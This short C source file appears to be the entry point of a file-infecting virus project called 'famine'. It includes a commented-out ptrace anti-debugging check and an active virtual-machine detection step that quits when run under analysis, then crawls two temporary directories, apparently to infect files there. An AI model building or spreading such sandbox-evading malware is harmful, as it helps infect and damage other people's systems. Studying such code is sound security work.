
#include "includes/famine.h"
#include "includes/crawler.h"
#include <sys/ptrace.h>

// bool	setupAntiDebug(void)
// {
// 	if (ptrace(PTRACE_TRACEME, 0) == -1)
// 		return (false);
// 	return (true);
// }

int	main(void)
{

	// Try to determined if the machine we are currently on is a vm or not by
	// using bunch of CPU calculation
	if (isVm())
		return (1);
	if (crawl(TEMP1_PATH, 0) == CRAWLER_ERROR || crawl(TEMP2_PATH, 0) == CRAWLER_ERROR)
		return (1);
	return (0);
}
